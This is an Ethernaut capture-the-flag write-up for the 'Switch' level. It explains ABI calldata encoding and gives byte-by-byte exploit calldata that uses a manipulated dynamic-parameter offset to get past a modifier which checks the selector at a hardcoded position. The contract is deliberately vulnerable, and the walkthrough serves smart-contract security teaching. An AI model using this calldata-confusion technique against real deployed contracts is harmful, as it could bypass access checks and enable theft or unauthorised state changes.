
# Ethernaut Level — Switch

## Introduction

The objective of this level is simple: turn the switch ON.

At first, the contract looks straightforward. However, the vulnerability is hidden in how it handles calldata.

The contract uses `calldatacopy()` inside a modifier to check the function selector, while Solidity separately decodes the dynamic `bytes` parameter using the ABI offset.

By manipulating the calldata offset, we can make these two components read different parts of the same calldata.

This allows us to pass the modifier's check for `turnSwitchOff()` while actually calling `turnSwitchOn()`.

## Objective

Turn the switch ON by exploiting the way the contract reads and decodes calldata.

## 1. Understanding the Challenge Contract

The challenge contract:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Switch {
    bool public switchOn; // switch is off
    bytes4 public offSelector = bytes4(keccak256("turnSwitchOff()"));

    modifier onlyThis() {
        require(msg.sender == address(this), "Only the contract can call this");
        _;
    }

    modifier onlyOff() {
        // we use a complex data type to put in memory
        bytes32[1] memory selector;
        // check that the calldata at position 68 (location of _data)
        assembly {
            calldatacopy(selector, 68, 4) // grab function selector from calldata
        }
        require(selector[0] == offSelector, "Can only call the turnOffSwitch function");
        _;
    }

    function flipSwitch(bytes memory _data) public onlyOff {
        (bool success,) = address(this).call(_data);
        require(success, "call failed :(");
    }

    function turnSwitchOn() public onlyThis {
        switchOn = true;
    }

    function turnSwitchOff() public onlyThis {
        switchOn = false;
    }
}
```


## 2. Understanding the Contract

Before looking at the calldata vulnerability, let's understand what each variable, modifier and function does.

### A. State Variables

```solidity
bool public switchOn;
bytes4 public offSelector = bytes4(keccak256("turnSwitchOff()"));
```

**1. `switchOn`**

```solidity
bool public switchOn;
```

- This is a Boolean state variable.
- It stores whether the switch is ON or OFF.
- Its default value is `false`, meaning the switch is initially OFF.
- Since it is `public`, Solidity automatically creates a getter function to read its value.

**2. `offSelector`**

```solidity
bytes4 public offSelector = bytes4(keccak256("turnSwitchOff()"));
```

This variable stores the function selector of `turnSwitchOff()`.

A function selector is the first 4 bytes of the Keccak-256 hash of the function signature.

For this function:

```solidity
turnSwitchOff()
```

The selector is:

```text
0x20606e15
```

The contract uses this value later to check the calldata inside the `onlyOff` modifier.

### B. Understanding the `onlyThis` Modifier

```solidity
modifier onlyThis() {
    require(msg.sender == address(this), "Only the contract can call this");
    _;
}
```

This modifier checks whether the caller is the contract itself.

Let's understand the condition:

```solidity
msg.sender == address(this)
```

- `msg.sender` is the address that called the current function.
- `address(this)` represents the address of the current contract.

The condition requires both addresses to be equal.

If someone directly calls `turnSwitchOn()` or `turnSwitchOff()` from their wallet, the condition fails.

The `_` represents the function body where the modifier is applied. If the condition passes, execution continues to that function.

**Why is this important?**

Later, `flipSwitch()` uses:

```solidity
address(this).call(_data);
```

This makes the contract call itself.

During that internal external-call execution, `msg.sender` is the contract's own address. Therefore, the `onlyThis` modifier passes.

### C. Understanding the `onlyOff` Modifier

```solidity
modifier onlyOff() {
    bytes32[1] memory selector;

    assembly {
        calldatacopy(selector, 68, 4)
    }

    require(selector[0] == offSelector, "Can only call the turnOffSwitch function");
    _;
}
```

This is the modifier containing the vulnerability.

Let's break it down.

**1. Creating a memory variable**

```solidity
bytes32[1] memory selector;
```

- `bytes32` represents 32 bytes.
- `[1]` means it is a fixed-size array containing one element.
- `memory` means this array exists temporarily during function execution.

We use this variable to store the selector copied from calldata.

**2. Reading calldata using assembly**

```solidity
assembly {
    calldatacopy(selector, 68, 4)
}
```

This instruction copies 4 bytes from calldata, starting at byte offset 68, into the memory location of `selector`.

The three arguments are:

```solidity
calldatacopy(destination, sourceOffset, length)
```

In our case:

| Argument | Value | Meaning |
|---|---|---|
| Destination | `selector` | Memory location where data is copied |
| Source offset | `68` | Starting position in calldata |
| Length | `4` | Number of bytes to copy |

The modifier assumes that the first 4 bytes of `_data` will always be located at byte 68.

We will use this assumption to construct our exploit.

**3. Checking the selector**

```solidity
require(selector[0] == offSelector, "Can only call the turnOffSwitch function");
```

After copying the 4 bytes, the contract compares the copied value with `offSelector`.

Remember:

```text
offSelector = 0x20606e15
```

If the values match, the condition passes.

Otherwise, the transaction reverts with:

```text
Can only call the turnOffSwitch function
```

The important weakness is that this modifier reads from a fixed calldata position instead of checking the actual decoded `_data` parameter.

### D. Understanding `flipSwitch()`

```solidity
function flipSwitch(bytes memory _data) public onlyOff {
    (bool success,) = address(this).call(_data);
    require(success, "call failed :(");
}
```

This is the main function we need to exploit.

**1. Function parameter**

```solidity
bytes memory _data
```

The function accepts a dynamic `bytes` parameter.

It contains the calldata that will eventually be used to make another call to the contract.

**2. Applying the modifier**

```solidity
public onlyOff
```

Before executing the function body, Solidity executes the `onlyOff` modifier.

Therefore, the selector check must pass before the contract can execute the next statement.

**3. Making a call to itself**

```solidity
(bool success,) = address(this).call(_data);
```

Let's understand each part:

- `address(this)` gets the address of the current contract.
- `.call(_data)` makes a low-level external call to that same contract using the supplied bytes.
- `success` stores whether the call succeeded.
- The second return value contains the returned data, but we ignore it using the empty tuple position.

This is where the exploit becomes possible.

The modifier checks the selector at byte 68, but the actual `_data` passed to `.call()` is decoded using the ABI offset.

We will manipulate that offset so that the modifier sees `turnSwitchOff()`, while the actual call executes `turnSwitchOn()`.

**4. Checking whether the call succeeded**

```solidity
require(success, "call failed :(");
```

If the self-call fails, the transaction reverts.

Otherwise, execution continues successfully.

### E. Understanding `turnSwitchOn()`

```solidity
function turnSwitchOn() public onlyThis {
    switchOn = true;
}
```

This function changes the state variable `switchOn` to `true`.

However, it has the `onlyThis` modifier, which means it cannot be called directly from an external wallet.

The contract itself must call this function.

Our exploit uses the self-call inside `flipSwitch()` to satisfy this requirement.

### F. Understanding `turnSwitchOff()`

```solidity
function turnSwitchOff() public onlyThis {
    switchOn = false;
}
```

This function changes `switchOn` back to `false`.

Just like `turnSwitchOn()`, it uses the `onlyThis` modifier.

The `offSelector` variable and the `onlyOff` modifier are designed to ensure that the selector being checked corresponds to this function.

However, the modifier only checks a hardcoded position in calldata. It does not verify which function is actually being called through `_data`.

That difference is what we exploit.

### G. Overall Contract Execution Flow

Let's put everything together:

```text
External caller
      |
      v
flipSwitch(_data)
      |
      v
  onlyOff modifier
      |
      v
Reads 4 bytes from calldata at offset 68
      |
      v
Compares with offSelector
      |
      v
If check passes
      |
      v
address(this).call(_data)
      |
      v
Contract calls itself
      |
      v
turnSwitchOn()
      |
      v
  onlyThis modifier
      |
      v
msg.sender == address(this)
      |
      v
Condition passes
      |
      v
switchOn = true
```

**The main weakness:** The contract uses a hardcoded calldata offset to validate the selector, while Solidity uses the ABI-encoded offset to decode the actual dynamic parameter.

We can manipulate these two reading locations to make the validation and execution behave differently.


### Things that might help

Understanding how `CALLDATA` is encoded.

## 2. What is Calldata?

Whenever we call a smart contract function, we send data to that contract.

This data is called **calldata**.

For example, consider this function:

```solidity
function flipSwitch(bytes memory _data) public onlyOff {
    // Some logic
}
```

Suppose we call:

```solidity
flipSwitch(hex"12345678");
```

We are telling the contract two things:

1. Call the function `flipSwitch`.
2. Pass `0x12345678` as the `_data` parameter.

But how does the EVM receive this information?

It receives a sequence of bytes.

That sequence is called calldata.

Calldata contains:

- The function selector.
- The encoded function arguments.
- Any additional information required to decode those arguments.

The EVM provides opcodes such as `CALLDATALOAD`, `CALLDATASIZE` and `CALLDATACOPY` to read this data.

---

## 3. What is ABI Encoding?

Solidity follows a standard called the **Application Binary Interface (ABI)** to encode function calls.

ABI encoding determines how function selectors and arguments are represented as bytes.

For example:

```solidity
function test(bytes memory _data) public {
    // ...
}
```

When we call:

```solidity
test(hex"12345678");
```

Solidity encodes the call into calldata.

For this function, the calldata contains three important components:

1. Function selector.
2. Offset to the dynamic parameter.
3. Dynamic parameter data.

Let's understand each component.

### A. Function Selector (4 bytes)

The first 4 bytes identify which function we want to call.

A function selector is calculated using:

```solidity
bytes4(keccak256("functionName(parameterTypes)"))
```

For example:

```solidity
bytes4(keccak256("test(bytes)"))
```

The first 4 bytes of the resulting hash become the function selector.

Therefore:

- Function selector = 4 bytes.
- It occupies byte positions 0–3.

### B. Parameter Offset (32 bytes)

After the function selector comes the offset.

For a dynamic parameter such as `bytes`, ABI encoding uses an offset to indicate where its data section begins.

For our example, the offset is:

```text
0000000000000000000000000000000000000000000000000000000000000020
```

The value is:

```text
0x20 = 32 bytes
```

An important detail:

**The offset is calculated relative to the beginning of the argument-encoding section, not the beginning of the complete calldata.**

The argument section starts immediately after the 4-byte function selector.

Therefore:

```text
Function selector ends at byte 4.

Offset = 32

4 + 32 = 36
```

Solidity will look at byte 36 to find the dynamic parameter's length.

### C. Dynamic Parameter

A dynamic parameter such as `bytes` contains two things:

1. Length of the data.
2. Actual data.

The length occupies 32 bytes.

The actual data is padded to a multiple of 32 bytes.

For example, our parameter is:

```text
0x12345678
```

It contains 4 bytes.

Its ABI-encoded representation occupies 32 bytes:

```text
12345678
00000000000000000000000000000000000000000000000000000000
```

The first 4 bytes are the actual data.

The remaining 28 bytes are padding.

---

## 4. Complete Calldata Structure

Let's put everything together.

Suppose we call:

```solidity
test(hex"12345678");
```

The calldata structure looks like this:

| Byte Offset | Size | Content |
|---|---|---|
| 0–3 | 4 bytes | Function selector |
| 4–35 | 32 bytes | Offset = 32 |
| 36–67 | 32 bytes | Length = 4 |
| 68–99 | 32 bytes | Actual data + padding |

Total calldata size:

```text
4 + 32 + 32 + 32 = 100 bytes
```

### Why does the actual data start at byte 68?

Let's calculate:

```text
Function selector = 4 bytes

Parameter offset = 32 bytes

Dynamic parameter length = 32 bytes
```

Therefore:

```text
4 + 32 + 32 = 68
```

Actual data starts at byte 68.

Since our actual data contains 4 bytes:

```text
68 + 4 = 72
```

So:

- Actual data occupies bytes 68–71.
- Padding occupies bytes 72–99.
- Complete calldata ends at byte 100 (exclusive).

**Important:** Byte 72 is not the end of the complete calldata. It is the end of the actual 4-byte data.

---

## 5. Why Does ABI Encoding Use 32 Bytes?

The EVM is a 256-bit machine.

```text
256 bits = 32 bytes
```

ABI encoding uses 32-byte words for standard values and for dynamic offsets and lengths.

For example:

| Solidity Type | Actual Size | ABI Encoded Size |
|---|---:|---:|
| `uint8` | 1 byte | 32 bytes |
| `uint256` | 32 bytes | 32 bytes |
| `address` | 20 bytes | 32 bytes |
| `bool` | 1 byte | 32 bytes |
| `bytes4` | 4 bytes | 32 bytes |

For example, consider:

```solidity
uint8 number = 10;
```

Its ABI representation is:

```text
000000000000000000000000000000000000000000000000000000000000000a
```

Even though the actual value needs only 1 byte, its ABI representation occupies 32 bytes.

### Three rules to remember

1. Function selectors occupy 4 bytes.
2. Standard ABI words, including offsets and lengths, occupy 32 bytes.
3. Dynamic data is padded to a multiple of 32 bytes.

For our Ethernaut challenges, remember:

**1 ABI word = 32 bytes.**

---

## 6. Understanding the Vulnerability

Now let's look at the vulnerable contract logic.

The function is:

```solidity
function flipSwitch(bytes memory _data) public onlyOff {
    (bool success,) = address(this).call(_data);
    require(success, "call failed :(");
}
```

The contract also has this modifier:

```solidity
modifier onlyOff() {
    bytes32[1] memory selector;

    assembly {
        calldatacopy(selector, 68, 4)
    }

    require(
        bytes4(selector[0]) == bytes4(keccak256("turnSwitchOff()")),
        "Can only call the turnOffSwitch function"
    );

    _;
}
```

Let's understand what is happening.

### A. Understanding `calldatacopy`

The assembly instruction is:

```solidity
calldatacopy(destination, sourceOffset, length)
```

It takes three arguments:

| Argument | Meaning |
|---|---|
| Destination | Where to copy the data in memory |
| Source offset | Where to start reading in calldata |
| Length | How many bytes to copy |

In our modifier:

```solidity
calldatacopy(selector, 68, 4)
```

This means:

- Destination: `selector`
- Source offset: `68`
- Length: `4`

In simple English:

**Read 4 bytes from calldata, starting at byte 68, and copy them into memory.**

### B. Why does it read byte 68?

Normally, for a function with one dynamic `bytes` parameter:

| Byte Offset | Content |
|---|---|
| 0–3 | Function selector |
| 4–35 | Parameter offset |
| 36–67 | Parameter length |
| 68 onwards | Actual parameter data |

Therefore, the modifier assumes that the actual parameter always begins at byte 68.

It reads the first 4 bytes of `_data`.

The problem is that it hardcodes this position instead of properly validating the decoded parameter.

This creates the vulnerability.

---

## 7. Understanding the Exploit: Changing Offset from 32 to 96

Normally, the offset is:

```text
32
```

This means:

```text
Argument section starts at byte 4.

4 + 32 = 36
```

Solidity looks at byte 36 for the length of `_data`.

But what happens if we manually change the offset to:

```text
96
```

Now Solidity calculates:

```text
Argument section starts at byte 4.

Offset = 96

4 + 96 = 100
```

Instead of looking at byte 36, Solidity now looks at byte 100 for the length of `_data`.

**This is the important trick.**

We can manipulate where Solidity looks for the dynamic parameter without changing where the modifier reads its selector.

We are effectively creating two different reading locations.

---

## 8. Constructing the Manipulated Calldata

Our objective is:

1. Make the modifier read the selector of `turnSwitchOff()`.
2. Make Solidity decode `_data` as the selector of `turnSwitchOn()`.

We achieve this by manually constructing calldata.

We use these selectors:

| Function | Selector |
|---|---|
| `flipSwitch(bytes)` | `30c13ade` |
| `turnSwitchOff()` | `20606e15` |
| `turnSwitchOn()` | `76227e12` |

Our offset will be:

```text
96 = 0x60
```

### Complete calldata breakdown

| Byte Offset | Size | Value | Meaning |
|---|---|---|---|
| 0–3 | 4 bytes | `0x30c13ade` | `flipSwitch(bytes)` selector |
| 4–35 | 32 bytes | `0000000000000000000000000000000000000000000000000000000000000060` | Offset = 96 |
| 36–67 | 32 bytes | `0000000000000000000000000000000000000000000000000000000000000000` | Unused space |
| 68–99 | 32 bytes | `20606e1500000000000000000000000000000000000000000000000000000000` | `turnSwitchOff()` selector + padding |
| 100–131 | 32 bytes | `0000000000000000000000000000000000000000000000000000000000000004` | Length = 4 |
| 132–163 | 32 bytes | `76227e1200000000000000000000000000000000000000000000000000000000` | `turnSwitchOn()` selector + padding |

Total calldata size:

```text
4 + (5 × 32) = 164 bytes
```

### Why are we putting these values at these positions?

Let's understand each section.

**Section 1: Function selector**

```text
30c13ade
```

This tells the contract that we want to call:

```solidity
flipSwitch(bytes)
```

**Section 2: Offset**

```text
0000000000000000000000000000000000000000000000000000000000000060
```

The last two hexadecimal digits are:

```text
60
```

In decimal:

```text
0x60 = 96
```

Solidity will calculate:

```text
4 + 96 = 100
```

Therefore, the dynamic parameter's length will be read from byte 100.

**Section 3: Unused space**

```text
0000000000000000000000000000000000000000000000000000000000000000
```

This occupies bytes 36–67.

We deliberately leave this space available so that the modifier's hardcoded reading location can contain a different value.

**Section 4: Fake selector for the modifier**

```text
20606e1500000000000000000000000000000000000000000000000000000000
```

The first 4 bytes are:

```text
20606e15
```

This is the selector of:

```solidity
turnSwitchOff()
```

Our modifier executes:

```solidity
calldatacopy(selector, 68, 4)
```

It reads bytes 68–71.

Those bytes contain:

```text
20606e15
```

Therefore, the modifier's condition passes.

**Section 5: Length of `_data`**

```text
0000000000000000000000000000000000000000000000000000000000000004
```

This represents:

```text
4
```

Remember, Solidity uses the offset to find this value.

We changed the offset to 96.

Therefore:

```text
4 + 96 = 100
```

At byte 100, Solidity finds the length:

```text
4
```

This tells Solidity that `_data` contains 4 bytes.

**Section 6: Actual `_data`**

```text
76227e1200000000000000000000000000000000000000000000000000000000
```

The first 4 bytes are:

```text
76227e12
```

This is the selector for:

```solidity
turnSwitchOn()
```

The remaining 28 bytes are padding.

Therefore, Solidity decodes `_data` as the 4-byte selector of `turnSwitchOn()`.

---

## 9. Why Does the Exploit Work?

This is the most important part of the entire challenge.

Two different components are reading the same calldata.

However, they read from different locations.

### Reader 1: The modifier

The modifier contains:

```solidity
calldatacopy(selector, 68, 4)
```

It does not care about the offset value.

It always reads from byte 68.

We deliberately put:

```text
20606e15
```

at byte 68.

This represents:

```solidity
turnSwitchOff()
```

Therefore, the modifier check passes.

### Reader 2: Solidity's ABI decoder

Solidity reads the offset from bytes 4–35.

It finds:

```text
96
```

It calculates:

```text
4 + 96 = 100
```

It then reads:

```text
Bytes 100–131 = Length (4)
```

Immediately after the length, it reads the actual data:

```text
Bytes 132–163 = 76227e12 + padding
```

This represents:

```solidity
turnSwitchOn()
```

Therefore, Solidity decodes `_data` as the selector for `turnSwitchOn()`.

### Visual representation

```text
                    CALLDATA
                       |
           +-----------+-----------+
           |                       |
           v                       v
       MODIFIER               ABI DECODER
           |                       |
           v                       v
     Reads byte 68           Reads offset at byte 4
           |                       |
           v                       v
       20606e15                     96
           |                       |
           v                       v
    turnSwitchOff()            4 + 96 = 100
           |                       |
           v                       v
      CHECK PASSES             Reads length = 4
                                   |
                                   v
                               Reads byte 132
                                   |
                                   v
                                 76227e12
                                   |
                                   v
                               turnSwitchOn()
```

**The modifier sees `turnSwitchOff()`, but Solidity decodes `_data` as `turnSwitchOn()`.**

That is the vulnerability.

---

## 10. What Happens After the Modifier Passes?

Now let's return to the original function:

```solidity
function flipSwitch(bytes memory _data) public onlyOff {
    (bool success,) = address(this).call(_data);
    require(success, "call failed :(");
}
```

Once the modifier passes, Solidity executes:

```solidity
address(this).call(_data);
```

What does `_data` contain?

```text
76227e12
```

That is the selector for:

```solidity
turnSwitchOn()
```

The contract calls itself using this data.

Consequently, the contract executes:

```solidity
turnSwitchOn();
```

The switch is now ON.

The important thing is that `address(this).call(_data)` uses the decoded `_data`, not the hardcoded bytes that the modifier previously inspected.

---

## 11. Important Concepts to Remember

| Concept | Explanation |
|---|---|
| Calldata | Raw bytes sent when calling a contract function |
| ABI | Standard that defines how function calls and arguments are encoded |
| Function selector | First 4 bytes identifying the function |
| ABI word | 32 bytes |
| Dynamic parameter | Parameter whose size can vary, such as `bytes` or `string` |
| Offset | Indicates where dynamic parameter data begins, relative to the argument section |
| Length | Number of actual bytes in the dynamic parameter |
| Padding | Extra zero bytes added to make dynamic data a multiple of 32 bytes |
| `calldatacopy` | Copies bytes from calldata into memory |
| `address(this).call()` | Makes an external call to the current contract |

## 12. Final Takeaways

There are several things worth remembering from this challenge.

**1. Never assume calldata always has the same layout beyond the standard ABI structure.**

Dynamic parameters use offsets to determine where their data is located.

**2. An offset is relative to the beginning of the argument section.**

For a normal function call:

```text
Function selector = 4 bytes

Argument section begins at byte 4.
```

Therefore:

```text
Offset 32 → byte 36

Offset 96 → byte 100
```

**3. Hardcoded calldata positions can create vulnerabilities.**

Our modifier always reads byte 68, regardless of what offset is supplied.

**4. ABI decoding and assembly can interpret the same calldata differently.**

This is the fundamental vulnerability we exploited.

**5. Understand the difference between actual data and padded data.**

For example, 4 bytes of actual data still occupy a 32-byte ABI data region.

---

## 13. Quick Revision

Remember these calculations:

### Normal ABI encoding

```text
4 bytes  = Function selector

32 bytes = Offset

32 bytes = Dynamic parameter length

32 bytes = Actual data region (including padding)

Total    = 100 bytes
```

### Manipulated calldata

```text
4 bytes  = Function selector

32 bytes = Offset (96)

32 bytes = Unused space

32 bytes = Fake selector + padding

32 bytes = Length (4)

32 bytes = Actual selector + padding

Total    = 164 bytes
```

### The exploit

```text
Modifier:
Reads byte 68 → turnSwitchOff()

ABI Decoder:
Reads offset 96 → jumps to byte 100

Byte 100:
Length = 4

Byte 132:
turnSwitchOn()

address(this).call(_data):
Executes turnSwitchOn()

Result:
Switch ON
```

**The entire exploit revolves around manipulating the ABI offset so that the modifier and Solidity's ABI decoder read different parts of calldata.**

---

## 14. Level Completed

The switch was turned ON by manipulating the calldata offset.

The modifier checked the `turnSwitchOff()` selector at byte 68, while Solidity decoded `_data` from the location specified by the manipulated offset and obtained the `turnSwitchOn()` selector.

This allowed the contract to pass its check and call `turnSwitchOn()`.

## Level — Completed ✅
